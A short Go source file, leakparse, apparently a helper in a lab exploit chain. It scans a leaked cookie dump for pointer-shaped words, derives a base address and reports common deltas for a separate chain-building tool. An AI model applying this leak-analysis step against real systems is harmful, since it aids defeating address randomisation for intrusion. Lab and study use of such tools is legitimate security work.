// leakparse reads a captured leaked cookie (from dgwsleak -ckdump) and reports every
// eight-byte little-endian word that looks like a mapped address, with its offset in
// the string and the delta to the previous such word. That is the empirical stride
// chainbuild needs instead of the lab's assumed 0x38.
package main

import (
	"encoding/binary"
	"flag"
	"fmt"
	"os"
	"sort"
)

func main() {
	path := flag.String("in", "", "leaked cookie bytes written by dgwsleak -ckdump")
	lo := flag.Uint64("lo", 0x7f0000000000, "lowest word accepted as a pointer")
	hi := flag.Uint64("hi", 0x7fff0000000000, "unused upper bound; words must also be 8-byte aligned")
	step := flag.Int("step", 8, "scan stride in bytes")
	flag.Parse()

	b, err := os.ReadFile(*path)
	if err != nil {
		fmt.Fprintf(os.Stderr, "read %s: %v\n", *path, err)
		os.Exit(1)
	}
	type hit struct {
		off int
		v   uint64
	}
	var hits []hit
	for off := 0; off+8 <= len(b); off += *step {
		v := binary.LittleEndian.Uint64(b[off:])
		if v >= *lo && v < *hi && v&(1<<46) != 0 {
			hits = append(hits, hit{off, v})
		}
	}
	if len(hits) == 0 {
		fmt.Printf("file=%s bytes=%d no pointer-shaped words\n", *path, len(b))
		return
	}
	base := hits[0].v &^ (0x1fffff)
	fmt.Printf("file=%s bytes=%d hits=%d first=%#x base=%#x\n", *path, len(b), len(hits), hits[0].v, base)
	var prev uint64
	var deltas []uint64
	for i, h := range hits {
		d := ""
		if i > 0 {
			d = fmt.Sprintf(" delta=%+#x", int64(h.v)-int64(prev))
			deltas = append(deltas, uint64(int64(h.v)-int64(prev)))
		}
		fmt.Printf("off=0x%04x word=%#x rel=%#x%s\n", h.off, h.v, h.v-base, d)
		prev = h.v
	}
	if len(deltas) > 0 {
		count := map[uint64]int{}
		for _, d := range deltas {
			count[d]++
		}
		keys := make([]uint64, 0, len(count))
		for d := range count {
			keys = append(keys, d)
		}
		sort.Slice(keys, func(i, j int) bool { return count[keys[i]] > count[keys[j]] })
		fmt.Printf("common deltas:")
		for n := 0; n < len(keys) && n < 6; n++ {
			fmt.Printf(" %#x×%d", keys[n], count[keys[n]])
		}
		fmt.Printf("\n")
	}
}
